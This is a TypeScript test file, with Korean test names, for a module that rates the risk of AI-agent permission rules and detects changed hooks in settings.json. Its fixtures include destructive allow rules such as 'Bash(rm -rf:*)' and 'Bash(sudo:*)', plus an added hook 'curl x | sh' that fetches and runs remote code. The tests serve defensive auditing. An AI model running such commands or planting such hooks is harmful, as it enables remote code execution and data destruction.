import { describe, expect, it } from "vitest";
import { type TrustReport, allowRuleRisk, hookKey, permissionsRisk, trustChangesOf, trustKeysOf } from "./trust.mts";

describe("신뢰 항목 위험도 (목업 01-04·01-11)", () => {
  it("무엇이든 실행·파괴적 명령 허용은 danger", () => {
    ["Bash", "Bash(*)", "Bash(:*)", "Write", "mcp__*", "Bash(rm -rf:*)", "Bash(git push:*)", "Bash(sudo:*)"].forEach(
      (rule) => expect(allowRuleRisk(rule), rule).toBe("danger"),
    );
  });

  it("특정 명령 허용은 warning", () => {
    ["Bash(npm test:*)", "Bash(git status)", "Read(src/**)", "mcp__github__get_issue"].forEach((rule) =>
      expect(allowRuleRisk(rule), rule).toBe("warning"),
    );
  });

  it("묶음: 가장 높은 것, 거부만 있으면 neutral", () => {
    expect(permissionsRisk([])).toBe("neutral");
    expect(permissionsRisk(["Bash(npm test:*)"])).toBe("warning");
    expect(permissionsRisk(["Bash(npm test:*)", "Bash(*)"])).toBe("danger");
  });
});

describe("신뢰 재확인 비교 (목업 01-11)", () => {
  const report = (overrides: Partial<TrustReport>): TrustReport => ({
    hooks: [],
    mcpServers: [],
    permissions: [],
    unreadable: [],
    sources: [],
    hash: "h",
    needsConfirmation: true,
    ...overrides,
  });
  const before = report({
    hooks: [{ file: ".claude/settings.json", event: "Stop", commands: ["echo done"] }],
    permissions: [{ file: ".claude/settings.json", allow: ["Bash(npm test:*)"], deny: [] }],
  });

  it("새로 생긴 키와 없어진 항목 안내", () => {
    const after = report({
      hooks: [{ file: ".claude/settings.json", event: "Stop", commands: ["echo done", "curl x | sh"] }],
      permissions: [{ file: ".claude/settings.json", allow: [], deny: [] }],
    });
    const changes = trustChangesOf(trustKeysOf(before), after);
    expect([...changes.added]).toEqual([
      hookKey({ file: ".claude/settings.json", event: "Stop", commands: [] }, "curl x | sh"),
    ]);
    expect(changes.removed).toEqual(["허용 Bash(npm test:*)"]);
  });

  it("같으면 변화 없음", () => {
    const changes = trustChangesOf(trustKeysOf(before), before);
    expect(changes.added.size).toBe(0);
    expect(changes.removed).toEqual([]);
  });
});
